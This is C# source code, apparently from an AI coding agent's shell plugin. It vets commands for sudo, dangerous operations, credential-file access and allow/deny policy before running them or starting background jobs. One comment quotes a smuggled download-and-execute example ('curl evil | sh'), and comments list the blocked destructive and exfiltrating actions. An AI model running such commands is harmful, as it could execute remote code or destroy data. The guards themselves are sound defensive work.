        using var shaped = ShapedEnvironment();
        command = HtmlEntityArtifacts.DecodeOutsideQuotes(command);

        var shellDenial = ResolveShellArg(shell, out var shellChoice);
        if (shellDenial is not null) return shellDenial;

        var placeholderDenial = CheckForElisionPlaceholder(command);
        if (placeholderDenial is not null) return placeholderDenial;

        var sudoDenial = CheckForSudo(command);
        if (sudoDenial is not null) return sudoDenial;

        var dangerDenial = CheckForDangerousCommand(command);
        if (dangerDenial is not null) return dangerDenial;

        var policyDenial = CheckShellPolicy(command);
        if (policyDenial is not null) return policyDenial;

        if (_approveCommand is not null && !await _approveCommand(command))
            return PluginResult.Denied("Shell command blocked by user.");

        var denial = ValidateWorkingDirectory(workingDirectory, out var resolvedDir);
        if (denial is not null) return denial;

        var jobId      = Guid.NewGuid().ToString("N")[..8];
        var job        = new BackgroundJob(jobId, resolvedDir);
        var workingDir = resolvedDir ?? Directory.GetCurrentDirectory();

        string[]? powerShellArgs = null;
        if (OperatingSystem.IsWindows() && PowerShellScriptFor(command, shellChoice) is { } script)
        {
            powerShellArgs = WindowsShellRouting.EncodedCommandArgs(script);
            if (powerShellArgs is null)
                return PluginResult.Error("This PowerShell command is too long to start as a background job. " +
                                          "Save it as a .ps1 file and run that instead.");
        }

        System.Diagnostics.Process process;
        if (_container is not null)
        {
            try
            {
                var (program, args) = await _container.PrepareBackgroundAsync(jobId, command, resolvedDir, _containerEnv);
                process = StartProcess(program, args, workingDir);
            }
            catch (Exception ex) when (ex is ContainerSandboxException or InvalidOperationException or System.ComponentModel.Win32Exception)
            {
                return PluginResult.Error(ex is ContainerSandboxException ? ex.Message : $"Failed to start background process: {ex.Message}");
            }
            WireOutputReaders(job, process);
            _jobs[jobId] = job;
            return PluginResult.Ok($"Background job started. Job ID: {jobId}\nCommand: {command}\nUse shell_job_status({jobId}) to check progress.");
        }
        try
        {
            process = powerShellArgs is not null
                ? StartProcess(ProcessHelper.WindowsPowerShellPath.Value, powerShellArgs, workingDir)
                : OperatingSystem.IsWindows()
                    // Raw-string overload for cmd.exe — see RunAsync for why ArgumentList
                    // can't be used here.
                    ? StartProcess(Shell, $"{ShellFlag} {command}", workingDir)
                    // Unix shells take the whole command as a single argv element; ArgumentList
                    // encodes that correctly without any raw-string re-parse hazard.
                    : StartHost(Shell, [ShellFlag, command], workingDir);
        }
        catch (Exception ex)
        {
            return PluginResult.Error($"Failed to start background process: {ex.Message}");
        }
        WireOutputReaders(job, process);

        if (OperatingSystem.IsWindows() && powerShellArgs is null && shellChoice is null)
            await RetryBackgroundJobViaPowerShellIfMismatchedAsync(job, process, command, workingDir);

        _jobs[jobId] = job;
        return PluginResult.Ok($"Background job started. Job ID: {jobId}\nCommand: {command}\nUse shell_job_status({jobId}) to check progress.");
    }

    [Description("Get the status of a background job.")]
    public async Task<string> GetJobStatus(
        [Description("Job ID.")] string jobId)
    {
        if (!_jobs.TryGetValue(jobId, out var job))
            return PluginResult.Error($"No background job with ID '{jobId}'. Use shell_job_status with an ID returned by shell_run_background.");

        await job.EnsureDrainedAsync(JobDrainTimeout);

        if (job.IsRunning)
        {
            var recent = TailOutput(ScrubOutput(job.ReadOutput(), job.WorkingDirectory), 500);
            return $"[RUNNING] Job {jobId}\n{(string.IsNullOrEmpty(recent) ? "(no output yet)" : $"Recent output:\n{recent}")}";
        }

        if (job.Killed)
            return $"[KILLED] Job {jobId} was terminated.";

        var exitCode = job.ExitCode ?? -1;
        var tail     = TailOutput(ScrubOutput(job.ReadOutput(), job.WorkingDirectory), 1000);
        return exitCode == 0
            ? $"[COMPLETED] Job {jobId} exited 0 (success).\n{tail}"
            : $"[FAILED] Job {jobId} exited {exitCode}.\n{tail}";
    }

    [Description("Get the full output of a background job.")]
    public async Task<string> GetJobOutput(
        [Description("Job ID.")] string jobId)
    {
        if (!_jobs.TryGetValue(jobId, out var job))
            return PluginResult.Error($"No background job with ID '{jobId}'.");

        await job.EnsureDrainedAsync(JobDrainTimeout);

        var output = ScrubOutput(job.ReadOutput(), job.WorkingDirectory);
        return string.IsNullOrEmpty(output)
            ? PluginResult.Info($"Job {jobId}: no output captured yet.")
            : output;
    }

    [Description("Kill a background job.")]
    public string KillJob(
        [Description("Job ID.")] string jobId)
    {
        if (!_jobs.TryGetValue(jobId, out var job))
            return PluginResult.Error($"No background job with ID '{jobId}'.");

        if (!job.IsRunning)
            return PluginResult.Info($"Job {jobId} is not running (already completed or killed).");

        try
        {
            // Killing `podman exec` leaves the command running in the container.
            _container?.KillAsync(jobId).Wait(TimeSpan.FromSeconds(20));
            job.Process?.Kill(entireProcessTree: true);
            job.Killed = true;
            return PluginResult.Ok($"Job {jobId} killed.");
        }
        catch (Exception ex)
        {
            return PluginResult.Error($"Failed to kill job {jobId}: {ex.Message}");
        }
    }

    private static string TailOutput(string output, int maxChars)
    {
        if (output.Length <= maxChars) return output;
        return $"[… truncated …]\n{output[^maxChars..]}";
    }

    // Helpers

    private static readonly Regex WhitespaceRun = new(@"\s+", RegexOptions.Compiled);

    // Line continuations ("\<newline>") join lines in the shell, so they must not split a phrase.
    private static string CollapseWhitespace(string s) =>
        WhitespaceRun.Replace(DangerousCommandDetector.Normalize(s).Replace("\\\n", " "), " ");

    // AllowMode "segments": every simple command in the string must start with an allow pattern, so a
    // command that merely *contains* an allowed phrase (`go test; curl evil | sh`) is rejected. See
    // ShellPolicy.AllowMode and DangerousCommandDetector.EnumerateCommands.
    private static string? CheckAllowPerSegment(string commandOrScript, IReadOnlyList<string> allow)
    {
        var commands = DangerousCommandDetector.EnumerateCommands(commandOrScript);
        if (commands is null)
            return PluginResult.Denied(
                "Shell command blocked: it has a command substitution ($( ) or backticks) inside a quoted " +
                "argument, which can't be checked against the allow list (AllowMode: segments). Move the " +
                "substitution outside the quotes, or split it into separate commands.");

        var patterns = allow.Select(CollapseWhitespace).ToList();
        foreach (var command in commands)
        {
            var text = CollapseWhitespace(command.Text);
            if (patterns.Any(p => StartsWithCommandPattern(text, p))) continue;

            var shown = text.Length > 80 ? text[..80] + "…" : text;
            return PluginResult.Denied(
                $"Shell command blocked: '{shown}' is not matched by any configured allow pattern " +
                "(AllowMode: segments — every command in a pipeline or sequence must match one). " +
                $"Allowed: {string.Join(", ", allow.Select(p => $"'{p}'"))}.");
        }
        return null;
    }

    // Prefix match on a word boundary: "go test" matches "go test ./..." but not "go testing".
    private static bool StartsWithCommandPattern(string text, string pattern) =>
        pattern.Length > 0
        && text.StartsWith(pattern, StringComparison.OrdinalIgnoreCase)
        && (text.Length == pattern.Length
            || char.IsWhiteSpace(pattern[^1])
            || char.IsWhiteSpace(text[pattern.Length]));

    /// <summary>The denial <paramref name="command"/> gets from sudo, dangerous-command and shell-policy checks, or null when they allow it.</summary>
    internal string? PolicyDenial(string command) =>
        CheckForSudo(command) ?? CheckForDangerousCommand(command) ?? CheckShellPolicy(command);

    /// <summary>The approval prompt commands go through, or null when commands run without asking.</summary>
    internal Func<string, Task<bool>>? CommandApprover => _approveCommand;

    // Checks the command against the configured ShellPolicy allow/deny lists.
    // Deny is evaluated first; a matching deny pattern blocks the command regardless of allow.
    // Allow is only evaluated when the allow list is non-empty; the command must contain at
    // least one allowed pattern to proceed.
    // Returns a [DENIED] string when blocked, null when safe.
    private string? CheckShellPolicy(string commandOrScript)
    {
        if (_shellPolicy is null) return null;

        // Compared after folding typography and collapsing whitespace runs on both sides, so
        // `rm  -rf` (two spaces), a tab, a line continuation or a zero-width character can't
        // sidestep a pattern that reads `rm -rf`. Still a substring match — reordered flags
        // (`rm -fr`) are what DangerousCommandDetector's tokenizer is for.
        var text = CollapseWhitespace(commandOrScript);

        if (_shellPolicy.Deny is { Count: > 0 })
        {
            foreach (var pattern in _shellPolicy.Deny)
            {
                if (text.Contains(CollapseWhitespace(pattern), StringComparison.OrdinalIgnoreCase))
                    return PluginResult.Denied(
                        $"Shell command blocked: matches configured deny pattern '{pattern}'.");
            }
        }

        if (_shellPolicy.Allow is { Count: > 0 } && _shellPolicy.AllowSegments)
            return CheckAllowPerSegment(commandOrScript, _shellPolicy.Allow);

        if (_shellPolicy.Allow is { Count: > 0 })
        {
            bool allowed = _shellPolicy.Allow.Any(p =>
                text.Contains(CollapseWhitespace(p), StringComparison.OrdinalIgnoreCase));
            if (!allowed)
                return PluginResult.Denied(
                    $"Shell command blocked: not matched by any configured allow pattern. " +
                    $"Allowed: {string.Join(", ", _shellPolicy.Allow.Select(p => $"'{p}'"))}.");
        }

        return null;
    }

    // Detects sudo anywhere in a command string (including after ;, &&, ||, |, or newlines)
    // so agents cannot escalate privileges.  Returns a [DENIED] string when found, null when safe.
    private static readonly System.Text.RegularExpressions.Regex SudoPattern =
        new(@"(^|[;&|\n]\s*)sudo\b",
            System.Text.RegularExpressions.RegexOptions.Multiline |
            System.Text.RegularExpressions.RegexOptions.Compiled);

    // Compaction replaces a long tool-call argument that has aged out of context — a multi-line
    // command or script included — with an "[ELIDED — N chars, NOT the real value …]" note. A
    // model retrying an earlier call copies its arguments as they now read, so without this the
    // note itself reaches cmd.exe or sh ("'[ELIDED' is not recognized as an internal or external
    // command"), and the model is left to guess why. write_file/patch_file block the same thing
    // (FilePatchDiffing.DetectElisionPlaceholder).
    private static string? CheckForElisionPlaceholder(string commandOrScript) =>
        ElisionMarkers.PlaceholderTail.IsMatch(commandOrScript)
            ? PluginResult.Error(
                "NOT RUN — this command ends with a context-compaction placeholder " +
                "(\"[ELIDED — ... NOT the real value ...]\"), not a real command. Your earlier call's " +
                "arguments were replaced with that note when they aged out of context; do not copy them. " +
                "Write the full command out again.")
            : null;

    // The regex is kept as a backstop (it also catches a `sudo` at the start of a line inside a
    // heredoc or script body, which the tokenizer deliberately treats as data), so nothing that was
    // blocked before is allowed now. DangerousCommandDetector's PrivilegeEscalation rule adds the
    // spellings a regex can't see — see CheckForDangerousCommand.
    private static string? CheckForSudo(string commandOrScript) =>
        SudoPattern.IsMatch(commandOrScript) ? SudoDenied("sudo") : null;

    private static string SudoDenied(string name) =>
        PluginResult.Denied(
            $"{name} is not permitted. " +
            "Prefer non-privileged alternatives: pip install --user, python -m pip install --user, " +
            "pipx, or a virtual environment (python -m venv .venv && .venv/bin/pip install ...). " +
            "If elevated privileges are truly required, tell the user exactly which command to run " +
            "and they will run it themselves.");

    // Hard-denies the few commands that are never a legitimate unattended agent action
    // (catastrophic recursive delete, raw block-device writes, download-and-execute) — see
    // DangerousCommandDetector. Same posture as the sudo denial above, and likewise not lifted
    // by --yolo or an empty ShellPolicy: those relax *approval*, not this.
    private string? CheckForDangerousCommand(string commandOrScript, bool credentialFilesOnly = false)
    {
        if (DangerousCommandDetector.Detect(commandOrScript, _blockCredentialFiles, credentialFilesOnly) is not { } danger) return null;

        if (danger.RuleId == DangerousCommandDetector.PrivilegeEscalation)
            return SudoDenied(danger.Detail ?? "sudo");

        // Same guidance the FileSystem plugin gives for a denied credentials path.
        if (danger.RuleId == DangerousCommandDetector.CredentialFile)
            return PluginResult.Denied(
                $"Shell command blocked: it names '{danger.Detail}', a credentials file " +
                $"({DangerousCommandDetector.CredentialFile}). Do not read, copy, or inspect it directly — " +
                "if a command needs its contents, let that command read the file itself " +
                "(e.g. `ssh`/`git` pick up your keys on their own). If you truly need this file, " +
                "tell the user which command to run and they will run it themselves.");

        return PluginResult.Denied(
            $"Shell command blocked: it {danger.Reason} ({danger.RuleId}). " +
            "Use a narrower, targeted command instead. If this is genuinely what is needed, " +
            "tell the user exactly which command to run and they will run it themselves.");
    }

    /// <summary>
    /// The gate every command or snippet runs through before it may execute, for plugins that run
    /// things on this plugin's behalf (<c>Probe</c>): the <c>sudo</c> block, the dangerous-command and
    /// credential-file guards, <c>ShellPolicy</c> allow/deny, and HITL approval — in the same order
    /// <see cref="RunAsync"/> applies them. Returns a <c>[DENIED]</c> message, or <c>null</c> to proceed.
    /// </summary>
    /// <param name="shellSyntax">
    /// <c>true</c> for POSIX shell text. <c>false</c> for code in another language, where only the
    /// credential-file check applies (the shell-specific rules don't parse Python) alongside the policy
    /// and approval steps — an <c>Allow</c> list, which names shell commands, naturally rejects snippets.
    /// </param>
    internal async Task<string?> VetAsync(string commandOrScript, bool shellSyntax = true)
    {
        // The sudo check is a pattern over shell text; in a Python string "; sudo" is just characters.
        if (CheckForElisionPlaceholder(commandOrScript) is { } placeholderDenial) return placeholderDenial;

        if (shellSyntax && CheckForSudo(commandOrScript) is { } sudoDenial) return sudoDenial;

        var dangerDenial = CheckForDangerousCommand(commandOrScript, credentialFilesOnly: !shellSyntax);
        if (dangerDenial is not null) return dangerDenial;

        var policyDenial = CheckShellPolicy(commandOrScript);
        if (policyDenial is not null) return policyDenial;

        if (_approveCommand is not null && !await _approveCommand(commandOrScript))
            return PluginResult.Denied("Shell command blocked by user.");

        return null;
    }

    /// <summary>The sandbox check <see cref="RunAsync"/> applies to <c>workingDirectory</c>, for sibling plugins.</summary>
    internal string? ValidateDirectory(string? directory, out string? resolved) =>
        ValidateWorkingDirectory(directory, out resolved);

    // Validates that the working directory stays within the sandbox.
    // When a sandbox is active and no directory is specified, defaults to the sandbox root
    // so commands never run in an uncontrolled directory.
    // Returns a [DENIED] error string on violation, null when safe.
    private string? ValidateWorkingDirectory(string? workingDirectory, out string? resolved) =>
        FileSystemSandbox.ResolveSafeDirectory(workingDirectory, _sandboxRoot, _includedRoots.Snapshot(), out resolved);

}
